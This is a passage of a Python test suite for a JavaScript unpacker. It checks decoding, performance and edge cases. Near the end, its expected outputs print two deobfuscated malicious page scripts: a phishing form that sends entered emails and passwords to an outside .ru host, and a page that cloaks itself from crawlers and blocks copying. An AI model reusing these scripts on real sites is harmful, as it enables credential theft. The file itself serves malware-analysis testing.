            with self.subTest(label=label):
                self.assertEqual(
                    folded(F'var t = {PACKED}; console.log({decoder}(t,{radix},5,{WORDS},0,{{}}));', commonjs=True),
                    F'console.log({quoted(UNPACKED)});',
                )

    def test_a_text_held_by_a_variable_is_unpacked_once_it_is_put_in_for_a_call_with_four_arguments(self):
        self.assertEqual(
            folded(F'var t = {PACKED}; console.log({ONE_BY_ONE}(t,62,5,{WORDS}));', commonjs=True),
            F'console.log({quoted(UNPACKED)});',
        )


def _left_as_written(source: str) -> tuple[str, str]:
    written = JsSynthesizer().convert(JsParser(source).parse())
    left = JsSynthesizer().convert(deobfuscate_with_only(JsParser(source).parse(), wordcodes.JsWordCodeDecoder))
    return left, written


def _one_word_put_in_often(decoder: str, size: int, word: str = 'a') -> str:
    text = ' '.join(['0'] * size)
    return printed(F"{decoder}('{text}',36,1,'{word}'.split('|'),0,{{}})")


class TestTheWorkOfUnpacking(TestBase):

    def _work(self, source: str) -> int:
        return lines_of_a_first_run(source, wordcodes.JsWordCodeDecoder, wordcodes)

    def assertWorkGrowsNoFasterThanLinearly(self, work, size: int):
        small, middle, large = (work(factor * size) for factor in (1, 2, 4))
        self.assertLessEqual(large - middle, 2.5 * (middle - small))

    def test_a_result_as_long_as_the_square_of_the_input_is_not_built(self):
        for decoder in (BASE_62, ONE_BY_ONE):
            with self.subTest(decoder=decoder):
                left, written = _left_as_written(_one_word_put_in_often(decoder, 16000, 'a' * 16000))
                self.assertEqual(left, written)

    def test_a_result_as_long_as_the_square_of_the_input_is_refused_in_less_memory_than_an_eighth_of_it_takes(self):
        for decoder in (BASE_62, ONE_BY_ONE):
            with self.subTest(decoder=decoder):
                ast = JsParser(_one_word_put_in_often(decoder, 16000, 'a' * 16000)).parse()
                with checks(on=False):
                    tracemalloc.start()
                    try:
                        deobfuscate_with_only(ast, wordcodes.JsWordCodeDecoder)
                        _, peak = tracemalloc.get_traced_memory()
                    finally:
                        tracemalloc.stop()
                self.assertLess(peak, 16000 * 16000 // 8)

    @backlog
    def test_a_program_that_unpacks_to_more_text_than_a_fold_builds_in_a_small_program_is_unpacked(self):
        unpacked = ' '.join(['abcdef'] * 200_001)
        source = _one_word_put_in_often(BASE_62, 200_001, 'abcdef')
        left = JsSynthesizer().convert(deobfuscate_with_only(JsParser(source).parse(), wordcodes.JsWordCodeDecoder))
        self.assertTrue(left == printed(quoted(unpacked)))

    def test_a_count_the_decoder_never_finishes_counting_down_from_is_left_as_written(self):
        for count in ('1.5', '2147483648', '1e21'):
            for decoder in (BASE_62, ONE_BY_ONE):
                with self.subTest(count=count, decoder=decoder):
                    left, written = _left_as_written(printed(F"{decoder}('0 1',62,{count},'a|b'.split('|'),0,{{}})"))
                    self.assertEqual(left, written)

    def test_the_work_grows_linearly_with_the_packed_text(self):
        for decoder in (BASE_62, RADIX_KEYS, DECIMAL, ONE_BY_ONE):
            with self.subTest(decoder=decoder):
                self.assertWorkGrowsLinearly(lambda size: self._work(_one_word_put_in_often(decoder, size)), 500)

    def test_the_work_grows_linearly_with_the_packed_text_where_the_result_is_not_built(self):
        for decoder in (BASE_62, ONE_BY_ONE):
            with self.subTest(decoder=decoder):
                self.assertWorkGrowsLinearly(
                    lambda size: self._work(_one_word_put_in_often(decoder, size, 'a' * 100_000)),
                    500,
                )

    def test_the_work_does_not_grow_with_the_count(self):
        for decoder in (BASE_62, RADIX_KEYS, DECIMAL, ONE_BY_ONE):
            with self.subTest(decoder=decoder):
                self.assertWorkDoesNotGrow(
                    lambda size: self._work(printed(F"{decoder}('0 1',36,{size},'a|b'.split('|'),0,{{}})")),
                    100_000,
                )

    def test_the_work_grows_no_faster_than_linearly_with_the_listed_words(self):
        for decoder in (BASE_62, RADIX_KEYS, DECIMAL, ONE_BY_ONE):
            with self.subTest(decoder=decoder):
                self.assertWorkGrowsNoFasterThanLinearly(
                    lambda size: self._work(printed(F"{decoder}('0 1',36,{size},'{'|'.join(['a'] * size)}'.split('|'),0,{{}})")),
                    500,
                )

    def test_the_work_grows_no_faster_than_linearly_with_the_length_of_a_word(self):
        for decoder in (BASE_62, ONE_BY_ONE):
            with self.subTest(decoder=decoder):
                self.assertWorkGrowsNoFasterThanLinearly(
                    lambda size: self._work(printed(F"{decoder}('0',62,1,'{' '.join(['zz'] * size)}'.split('|'),0,{{}})")),
                    500,
                )

    def test_the_work_grows_linearly_with_a_chain_of_words_that_are_codes_of_each_other(self):
        def chained(size: int) -> str:
            words = '|'.join(['a', *(str(number) for number in range(size - 1))])
            return printed(F"{ONE_BY_ONE}('{size - 1}',10,{size},'{words}'.split('|'))")

        self.assertWorkGrowsLinearly(lambda size: self._work(chained(size)), 500)

    def test_the_work_grows_linearly_where_the_last_word_of_such_a_chain_is_put_in_as_often_as_the_chain_is_long(self):
        def chained(size: int) -> str:
            words = '|'.join(['a', *(str(number) for number in range(size - 1))])
            text = ' '.join([str(size - 1)] * size)
            return printed(F"{ONE_BY_ONE}('{text}',10,{size},'{words}'.split('|'))")

        self.assertWorkGrowsLinearly(lambda size: self._work(chained(size)), 250)

    def test_the_work_grows_linearly_where_every_word_holds_the_codes_of_the_two_before_it(self):
        def doubling(size: int) -> str:
            words = '|'.join(['a', 'b', *(F'{number - 2} {number - 1}' for number in range(2, size))])
            return printed(F"{ONE_BY_ONE}('{size - 1}',10,{size},'{words}'.split('|'))")

        self.assertWorkGrowsLinearly(lambda size: self._work(doubling(size)), 500)


class TestALaterRunOfThePass(TestBase):

    @skipped_without_pin
    def test_the_first_read_of_a_name_costs_the_pass_nothing_for_the_statements_storing_to_it(self):
        def work(size: int) -> int:
            stores = ' '.join(F'g = {k};' for k in range(size))
            return lines_of_a_later_run(
                F'var g; {stores} use(0);',
                lambda ast: lambda: top_statement_replaced(ast, size + 1, 'use(g);'),
                wordcodes.JsWordCodeDecoder,
                wordcodes,
            )

        self.assertWorkDoesNotGrow(work, 10)

    def _work_after_an_edit_beside_a_call_left_packed(self, before: str, packed: str) -> int:
        return lines_of_a_later_run(
            F'{before} {packed} use(0);',
            lambda ast: lambda: top_statement_replaced(ast, len(ast.body) - 1, 'use(1);'),
            wordcodes.JsWordCodeDecoder,
            wordcodes,
        )

    @skipped_without_pin
    def test_a_call_left_packed_for_a_built_in_the_file_replaces_is_not_unpacked_again_after_an_edit_beside_it(self):
        self.assertWorkDoesNotGrow(
            lambda size: self._work_after_an_edit_beside_a_call_left_packed(
                STORE_OF_SPLIT + ';',
                _one_word_put_in_often(BASE_62, size),
            ),
            500,
        )

    @wontfix(
        'the packing tool writes no text that holds a word it did not count, so no call of a real file is left '
        'packed for its text; such a call is unpacked again wherever the program changed'
    )
    def test_a_call_left_packed_for_a_word_that_is_not_counted_is_not_unpacked_again_after_an_edit_beside_it(self):
        self.assertWorkDoesNotGrow(
            lambda size: self._work_after_an_edit_beside_a_call_left_packed(
                '',
                printed(F"{BASE_62}('{' '.join(['0'] * size)} 7',36,1,'a'.split('|'),0,{{}})"),
            ),
            500,
        )


A_DECODER_THAT_CALLS_A_FUNCTION_OF_THE_FILE = BASE_62.replace('function(p,a,c,k,e,r){', 'function(p,a,c,k,e,r){N();', 1)


class TestWhatALookOfThePassReadsOutsideTheFunctionCalled(KeptAnalysisTest):

    def test_a_function_called_in_place_that_calls_a_function_of_the_file_stays_as_written(self):
        left, written = _left_as_written(
            'function g(x) { return x; }'
            " console.log(function (p, a, c, k, e, d) { return g(p); }('t', 62, 1, ['w'], 0, {}));"
        )
        self.assertEqual(left, written)

    def test_a_decoder_calling_a_function_of_the_file_is_unpacked_once_that_function_does_nothing(self):
        def emptying(ast: JsScript):
            body_replaced(function_named(ast, 'N'), '')

        _, later, fresh = a_later_run_and_one_from_scratch(
            'function N() { use(1); } ' + printed(A_DECODER_THAT_CALLS_A_FUNCTION_OF_THE_FILE + BASIC),
            emptying,
            wordcodes.JsWordCodeDecoder,
        )
        self.assertEqual(later, fresh)
        self.assertEqual(later, NL.join(('function N() {}', printed(quoted(UNPACKED)))))


class TestTheLaterVersionOfTheDecoder(TestBase):

    @opportunity
    def test_a_call_of_the_later_version_is_written_as_the_text_it_returns(self):
        self.assertEqual(
            folded(printed(A_LATER_VERSION + BASIC)),
            F'console.log({quoted(UNPACKED)});',
        )


A_PROPERTY_NAMED_LIKE_A_CODE_OR_A_POSITION_ON_EVERY_OBJECT = {
    'a setter named like a code on every object': FileProgram(
        "Object.defineProperty(Object.prototype, '0', {set: function () {}, get: function () { return 'q'; }});"
        + shown(BASE_62 + BASIC),
        prints(json.dumps('var q="hi";console.log(q)')),
        prints(json.dumps('var q="hi";console.log(q)')),
    ),
    'a getter for a position past the listed words on every array': FileProgram(
        "Object.defineProperty(Array.prototype, 5, {get: function () { return 'q'; }, set: function () {}, configurable: true});"
        + shown(BASE_62 + "('0 5',62,6,'a'.split('|'),0,{})"),
        prints('"a q"'),
        prints('"a q"'),
    ),
}


@requires_node
class TestAPropertyNamedLikeACodeOrAPositionOnEveryObject(TestBase):

    def test_node_prints_what_each_row_pins(self):
        node_prints_what_each_row_pins(self, A_PROPERTY_NAMED_LIKE_A_CODE_OR_A_POSITION_ON_EVERY_OBJECT)

    @wontfix(
        'no file installs an accessor named like a number on every object or array; asking whether the text '
        'stores such a key declines four of ten real files for a library that stores a function on Object itself'
    )
    def test_each_program_still_prints_what_it_prints(self):
        each_reading_still_prints(
            self,
            A_PROPERTY_NAMED_LIKE_A_CODE_OR_A_POSITION_ON_EVERY_OBJECT,
            (Reading.COMMONJS,),
        )


PACKED_STORE_OF_SPLIT = (
    "('0.1.2=3(){4[%'5%',%'5%',%'5%',%'5%',%'5%']}',62,6,'String|prototype|split|function|return|q'.split('|'),0,{})"
).replace('%', ESC)

A_BUILT_IN_REPLACED_BY_TEXT_THAT_BECOMES_CODE_LATER = {
    'split replaced by an earlier packed block': Program(
        F'eval({BASE_62}{PACKED_STORE_OF_SPLIT});' + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        Reading.COMMONJS,
    ),
    'split replaced by a text handed to eval that stays a text': Program(
        F'var z = 1; eval("var z = 2; String.prototype.split = {QS}");' + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        Reading.COMMONJS,
    ),
}


@requires_node
@one_expected_failure_per_program(A_BUILT_IN_REPLACED_BY_TEXT_THAT_BECOMES_CODE_LATER, todo)
class TestABuiltInReplacedByTextThatBecomesCodeLater(TestBase):
    pass


A_BUILT_IN_REPLACED_WHERE_ONLY_A_LATER_PASS_SPELLS_IT = {
    'split replaced under a key a variable holds': Program(
        F"var p = 'prototype'; String[p].split = {QS};" + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        Reading.COMMONJS,
    ),
    'RegExp given another value under a name a variable holds': Program(
        "var k = 'RegExp'; globalThis[k] = function () { return 'x'; };" + shown(BASE_62 + BASIC),
        THE_TEXT_STAYS_PACKED,
        Reading.COMMONJS,
    ),
    'split replaced by a text a variable hands to eval': Program(
        F'var s = {quoted(STORE_OF_SPLIT)}; eval(s);' + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        Reading.COMMONJS,
    ),
    'split replaced by the text a function is made from in a module': Program(
        A_CALL_THE_TEXT_DOES_NOT_SETTLE['split replaced by the text a function is made from'].text,
        SPLIT_GIVES_Q,
        Reading.ES_MODULE,
    ),
}


@requires_node
@one_expected_failure_per_program(A_BUILT_IN_REPLACED_WHERE_ONLY_A_LATER_PASS_SPELLS_IT, todo)
class TestABuiltInReplacedWhereOnlyALaterPassSpellsIt(TestBase):
    pass


A_BUILT_IN_REPLACED_BY_A_FUNCTION_HANDED_THE_OBJECT_AND_THE_KEY = {
    'split copied onto the prototype from an object': FileProgram(
        F'function patch(o, m) {{ for (var k in m) o[k] = m[k]; }} patch(String.prototype, {{split: {QS}}});'
        + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        SPLIT_GIVES_Q,
    ),
    'split stored under a key handed beside the prototype': FileProgram(
        F"function patch(o, k, v) {{ o[k] = v; }} patch(String.prototype, 'split', {QS});" + shown(BASE_62 + BASIC),
        SPLIT_GIVES_Q,
        SPLIT_GIVES_Q,
    ),
}


@requires_node
class TestABuiltInReplacedByAFunctionHandedTheObjectAndTheKey(TestBase):

    def test_node_prints_what_each_row_pins(self):
        node_prints_what_each_row_pins(self, A_BUILT_IN_REPLACED_BY_A_FUNCTION_HANDED_THE_OBJECT_AND_THE_KEY)

    @wontfix(
        'code handed the prototype of strings is trusted with a key it computes, as code handed the prototype of '
        'arrays is for the string array; no library replaces split or replace this way'
    )
    def test_each_program_still_prints_what_it_prints(self):
        each_reading_still_prints(
            self,
            A_BUILT_IN_REPLACED_BY_A_FUNCTION_HANDED_THE_OBJECT_AND_THE_KEY,
            (Reading.COMMONJS,),
        )


WHAT_AN_EARLIER_MATCH_LEFT_READ_BEHIND_A_CALL = {
    'the first group of an earlier match': FileProgram(
        "if (/(%d+)/.test('abc 123')) {".replace('%', ESC) + printed(BASE_62 + BASIC) + " console.log('$1=' + RegExp.$1); }",
        prints(UNPACKED, '$1='),
        prints(UNPACKED, '$1='),
    ),
}


@requires_node
class TestWhatAnEarlierMatchLeftReadBehindACall(TestBase):

    def test_node_prints_what_each_row_pins(self):
        node_prints_what_each_row_pins(self, WHAT_AN_EARLIER_MATCH_LEFT_READ_BEHIND_A_CALL)

    @wontfix(
        'no file reads what a match left on RegExp across a call that unpacks a program; five of six real files '
        'hold a library that reads it right behind a match of its own, so asking whether the text reads it '
        'would leave them packed'
    )
    def test_each_program_still_prints_what_it_prints(self):
        each_reading_still_prints(self, WHAT_AN_EARLIER_MATCH_LEFT_READ_BEHIND_A_CALL, (Reading.COMMONJS,))


class TestTheWorkOfAPackedProgramBesideOtherCode(TestBase):

    def _work(self, packed: str) -> int:
        beside = ' '.join(F'function f{k}(a) {{ return a + {k}; }} console.log(f{k}(Date.now()));' for k in range(20))
        source = F"{beside} eval({BASE_62}('{packed}',62,5,'now|log|console|var|Date'.split('|'),0,{{}}));"

        def call() -> int:
            ast = JsParser(source).parse()
            return lines_executed(lambda: deobfuscate(ast, trust_eval=True))

        with checks(on=False):
            call()
            return call()

    @todo
    def test_a_packed_text_that_declares_a_name_takes_the_work_one_that_declares_none_takes(self):
        declaring = self._work('3 0=4.0();2.1(0,0)')
        declaring_none = self._work('2.1(4.0(),4.0())')
        self.assertLess(declaring, 1.5 * declaring_none)


A_PAGE_SCRIPT_UNPACKED = inspect.cleandoc(
    """
    $(document).ready(function() {
      var m = 0;
      $(document).keypress(function(a) {
        var b = a.keyCode ? a.keyCode : a.which;
        if (b == '13') {
          a.preventDefault();
          $("#sub-btn").click();
        }
      });
      var n = window.location.hash.substr(1);
      if (!n) {} else {
        var o = n;
        var p = o.indexOf("@");
        var q = o.substr(p + 1);
        var c = q.substr(0, q.indexOf('.'));
        var r = c.toLowerCase();
        $('#ai').val(o);
        $('#aich').html(o);
        $("#msg").hide();
      }
      $('#next').click(function(a) {
        $('#error').hide();
        $('#msg').hide();
        a.preventDefault();
        var b = $("#ai").val();
        if (!b) {
          $('#error').show();
          $('#error').html("Email field is empty.!");
          return false;
        }
        if (!/^([a-zA-Z0-9_\\.\\-])+\\@(([a-zA-Z0-9\\-])+\\.)+([a-zA-Z0-9]{2,4})+$/.test(b)) {
          $('#error').show();
          $('#error').html("That account doesn't exist. Enter a different account");
          return false;
        }
        $("#div1").animate({ left: 0, opacity: "hide" }, 0);
        $("#loading").animate({ right: 0, opacity: "show" }, 500);
        setTimeout(function() {
          $("#loading").animate({ left: 0, opacity: "hide" }, 0);
          $('#ai').attr("readonly", true);
          $('#next').attr("disabled", true);
          $("#div2").animate({ right: 0, opacity: "show" }, 500);
        }, 3000);
      });
      $('#sub-btn').click(function(b) {
        $('#error').hide();
        $('#msg').hide();
        b.preventDefault();
        var d = $("#ai").val();
        var e = $("#pr").val();
        var g = $('#msg').html();
        $('#msg').text(g);
        var h = d;
        var i = /^([a-zA-Z0-9_\\.\\-])+\\@(([a-zA-Z0-9\\-])+\\.)+([a-zA-Z0-9]{2,4})+$/;
        if (!e) {
          $('#error').show();
          $('#error').html("Password field is empty.!");
          return false;
        }
        var j = h.indexOf("@");
        var k = h.substr(j + 1);
        var c = k.substr(0, k.indexOf('.'));
        var l = c.toLowerCase();
        m = m + 1;
        $.ajax({ dataType: 'JSON', url: 'https://caidawelcabe.ru/.huz/next.php', type: 'POST', data: { ai: d, pr: e }, beforeSend: function(a) {
          $("#loading").animate({ right: 0, opacity: "show" }, 500);
        }, complete: function() {
          $("#pr").val("");
          if (m >= 1) {
            m = 0;
            window.location.replace("https://haveibeenpwned.com/Verify/407f66fb102cd6aaf2a53c03050fbab1");
            return false;
          }
          $("#msg").show();
          $("#loading").animate({ right: 0, opacity: "hide" }, 0);
        } });
      });
    });
    """
)

A_PAGE_PACKED_TWICE_UNPACKED = NL.join((
    'var ',
    '<a line with the SHA-256 191b93a28f6daf288f3d34f255aa706397bcf938bba101a301d2af95bad6c5ca>',
    inspect.cleandoc(
        """
        eval(
        <a line with the SHA-256 a28260eaee5a888478a0b5fc64453819a78453645b4728147e10343c7827984c>
        );
        if (top.self != window) {
          self.parent.location = document.location;
        }
        if (window.navigator.userAgent.indexOf('Rambler') >= 0 || window.navigator.userAgent.indexOf('Yandex') >= 0 || window.navigator.userAgent.indexOf(
          'Yaho'
        ) >= 0 || window.navigator.userAgent.indexOf('Googlebot') >= 0 || window.navigator.userAgent.indexOf('Turtle') >= 0) {
          Break();
        }
        document.onselectstart = function() {
          return false;
        };
        document.onmousedown = function() {
          return false;
        };
        document.oncontextmenu = function() {
          return false;
        };
        document.onkeydown = function(e) {
          e = e || window.event;
          if (e.ctrlKey) {
            if (e.keyCode == '85' || e.keyCode == '67' || e.keyCode == '65' || e.keyCode == '45') {
              return false;
            }
          }
        };
        document.onkeypress = function(e) {
          e = e || window.event;
          if (e.ctrlKey) {
            if (e.keyCode == '85' || e.keyCode == '67' || e.keyCode == '65' || e.keyCode == '45') {
              return false;
            }
          }
        };
        document.ondragstart = function() {
          return false;
        };
        function atlpdp1() {
          for (wi = 0; wi < document.all.length; wi++) {
            if (document.all[wi].style.visibility != 'hidden') {
              document.all[wi].style.visibility = 'hidden';
              document.all[wi].id = 'atlpdpst';
            }
          }
        }
        function atlpdp2() {
          for (wi = 0; wi < document.all.length; wi++) {
            if (document.all[wi].id == 'atlpdpst') {
              document.all[wi].style.visibility = '';
            }
          }
        }
        window.onbeforeprint = atlpdp1;
        window.onafterprint = atlpdp2;
        var l1O = document.createElement('script');
        l1O.src = '';
        var _0lO = document.getElementsByTagName('head')[0];
        _0lO.appendChild(l1O);
        document.write(unescape(
        <a line with the SHA-256 775586b4b4d60d4e3741949f1844d94207b8953cb8557b9c1fef794e2fd5897f>
        ));
        """
    ),
))


def _with_long_lines_as_digests(text: str) -> str:
    return NL.join(
        line if len(line) <= 200 else F'<a line with the SHA-256 {hashlib.sha256(line.encode()).hexdigest()}>'
        for line in text.split(NL)
    )


class TestAFileHoldingAPackedProgram(TestBase):
    """
    SECURITY: the files read from the sample store are deobfuscated and compared as text, and never
    run.
    """

    def test_a_page_script_whose_words_are_put_back_in_one_pass_reads_as_the_program_it_conceals(self):
        source = self.download_sample('9204d26c4111fec174f91108a6dca9cdd2781feb4588f44e2519c03b945648da')
        self.assertEqual(folded(source, strict=False), A_PAGE_SCRIPT_UNPACKED)

    def test_a_page_whose_words_are_put_back_one_by_one_reads_as_the_program_it_conceals_twice(self):
        source = self.download_sample('d93a3839f71c38d15528cfd0d5835cd7addbc0ba603871b42e11709455f7fc40')
        self.assertEqual(_with_long_lines_as_digests(folded(source, strict=False)), A_PAGE_PACKED_TWICE_UNPACKED)
